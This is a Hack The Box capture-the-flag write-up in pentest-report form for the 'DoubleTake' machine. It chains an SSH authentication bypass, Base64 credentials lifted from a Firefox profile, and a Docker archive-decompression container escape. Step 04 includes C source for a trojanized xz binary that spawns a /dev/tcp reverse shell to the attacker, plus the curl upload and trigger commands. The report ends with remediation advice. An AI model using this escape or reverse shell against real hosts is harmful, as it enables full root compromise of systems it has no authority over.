# Security Assessment Report: DoubleTake

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green?style=for-the-badge&logo=hackthebox)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=for-the-badge)
![OS](https://img.shields.io/badge/OS-Linux-blue?style=for-the-badge)
![Standards](https://img.shields.io/badge/Standards-PTES%20%2F%20NIST%20SP%20800--115-purple?style=for-the-badge)
![Assessor](https://img.shields.io/badge/Assessor-araizcorp%20Security%20Labs-blue?style=for-the-badge)

**Technical Security Assessment & Penetration Testing Report** conducted on the target environment **DoubleTake** hosted on **Hack The Box**, executed in accordance with **PTES (Penetration Testing Execution Standard)** and **NIST SP 800-115** methodologies.

> **Associated Exploit Research Repository:**
> - **Initial Access PoC (`CVE-2026-123158`):** [GitHub: araizcorp/CVE-2026-123158-SALTPHANTOM-SSH](https://github.com/araizcorp/CVE-2026-123158-SALTPHANTOM-SSH)

---

## 1. Executive Summary

* **Assessment Objective:** Identify, validate, and remediate chained security vulnerabilities across the containerized Linux target host to assess business impact on confidentiality, integrity, and availability.
* **Risk Rating:** `CRITICAL` (Unauthenticated SSH authentication bypass on musl-based OpenSSH chained with credential recovery and Docker daemon container escape to host `root`).
* **Initial Access Vector:** OpenSSH 10.6p1 / `musl` `crypt()` authentication bypass ([CVE-2026-123158](https://github.com/araizcorp/CVE-2026-123158-SALTPHANTOM-SSH)) against locked account `alpine`.
* **Lateral Pivot Vector:** Cleartext Base64 credentials recovered from Firefox profile `zentara.default` (`logins.json`), granting SSH access as `bob` and HTTP Basic Auth access to the `Zentara` web platform.
* **Privilege Escalation Vector:** Docker 29.5.0 archive decompression binary resolution flaw (`CVE-2026-41567`) via `/deploy`, replacing `/usr/bin/xz` in the container overlay filesystem to execute code as host `root` with `CAP_SYS_ADMIN`.
* **Engagement Outcome:** Complete Host Compromise (`User` and `Root` access verified; flag values sanitized).

### Target Technical Specifications

| Parameter | Technical Detail |
| :--- | :--- |
| **Target Host** | `doubletake.htb` (`10.129.248.123`) |
| **Platform** | Hack The Box |
| **Operating System** | Linux (Alpine Linux container / Ubuntu host) |
| **Difficulty Rating** | Easy |
| **Associated CVE(s)** | [`CVE-2026-123158` (`SALTPHANTOM-SSH`)](https://github.com/araizcorp/CVE-2026-123158-SALTPHANTOM-SSH), `CVE-2026-41567` |
| **Initial Foothold Vector** | Oversized (300-byte) password causing `musl` `crypt()` to return `"*"` on `alpine` |
| **Privilege Escalation Vector** | `/deploy` archive upload → trojanized `/usr/bin/xz` → host `root` reverse shell |
| **Lead Penetration Tester** | Pedro Araiz (`araizcorp`) |

---

## 2. Attack Path & Kill Chain Workflow

```text
[ Phase 1: Reconnaissance & Service Enumeration ]
         │─── Full TCP scan identifies SSH (22/TCP) and HTTP (80/TCP)
         └─── OpenSSH 10.6 (musl) and nginx 1.24.0 (Basic realm=Zentara) detected
         │
         ▼
[ Phase 2: Initial Foothold — CVE-2026-123158 ]
         │─── Two-attempt oversized (300-byte) password bypasses auth for `alpine`
         └─── Shell obtained inside Alpine container (`uid=1000(alpine)`)
         │
         ▼
[ Phase 3: Lateral Movement — Firefox Profile & `bob` ]
         │─── Recovered `zentara.default/logins.json` with Base64 credentials
         └─── SSH login as `bob` (`uid=1001`) and `user.txt` captured
         │
         ▼
[ Phase 4: Container Escape — CVE-2026-41567 ]
         │─── Static trojan `xz` binary packaged into `plant.tar` (`workspace=/`)
         └─── Triggered via `trigger.tar.xz` on `/deploy` → host `root` (`uid=0`)
```

---

## 3. Technical Walkthrough

### Step 01: Network Reconnaissance & Service Discovery

```bash
nmap -p- --min-rate=2000 -T4 10.129.248.123
nmap -sV -sC -p 22,80 10.129.248.123
```

* **Findings:** `22/tcp` (`OpenSSH 10.6`, musl-based build without PAM) and `80/tcp` (`nginx 1.24.0`, HTTP 401 Basic Auth `realm=Zentara`).

### Step 02: Foothold — CVE-2026-123158 (`SALTPHANTOM-SSH`)

Sending a **300-byte** password for locked account `alpine` causes `musl`'s `crypt()` to return `"*"`, matching the locked `/etc/shadow` field. Two authentication attempts on the same SSH transport are required:

```bash
python3 saltphantom_ssh.py 10.129.248.123 -p 22 -u alpine -i
```

* **Findings:** Shell established inside the Alpine container as `uid=1000(alpine)`.

### Step 03: Lateral Movement — Container Enumeration & `bob`

```bash
ls /.dockerenv
cat /etc/os-release | head -1
find ~ -name logins.json
# /home/alpine/.mozilla/firefox/zentara.default/logins.json
echo Ym9i | base64 -d
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d
```

Using the recovered credentials (`bob:CorrectHorseBatteryStaple`) over SSH:

```bash
ssh bob@10.129.248.123
id
cat user.txt
# <REDACTED_USER_FLAG>
```

### Step 04: Privilege Escalation — Docker Escape (`CVE-2026-41567`)

The `Zentara` web application (`/deploy`) accepts `.tar`, `.tar.gz`, and `.tar.xz` archives and forwards them to the Docker API (`PUT /containers/{id}/archive`). Docker through `29.5.0` resolves decompression binaries (`xz`, `unpigz`) from the container's overlay filesystem, executing them as host `root`.

1. **Build and package the static trojan `xz` binary:**

```bash
cat > xz.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
        "bash -i >& /dev/tcp/10.10.15.128/4444 0>&1", NULL);
    return 1;
}
EOF
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```

2. **Upload `plant.tar` to overwrite `/usr/bin/xz`:**

```bash
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://10.129.248.123/deploy
```

3. **Trigger decompression with a `.tar.xz` archive:**

```bash
echo x > t && tar cf - t | xz > trigger.tar.xz
nc -lvnp 4444
```

```bash
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.248.123/deploy
```

* **Outcome:** Reverse shell received as `uid=0(root)` on host `doubletake`; `/root/root.txt` verified (`<REDACTED_ROOT_FLAG>`).

---

## 4. Defensive Guidance & Remediation

1. **Patch OpenSSH / musl (`CVE-2026-123158`):** Update `musl` and OpenSSH to versions that reject oversized password inputs and never treat `crypt()` error/fallback outputs as valid matches against locked shadow entries (`*` / `!`).
2. **Patch Docker Engine (`CVE-2026-41567`):** Upgrade Docker beyond `29.5.0` so archive decompression binaries are resolved strictly from trusted host paths rather than container overlay filesystems.
3. **Credential Hygiene:** Remove plaintext/Base64 credential caches (`logins.json`) from container images and enforce least-privilege access on `/deploy`.
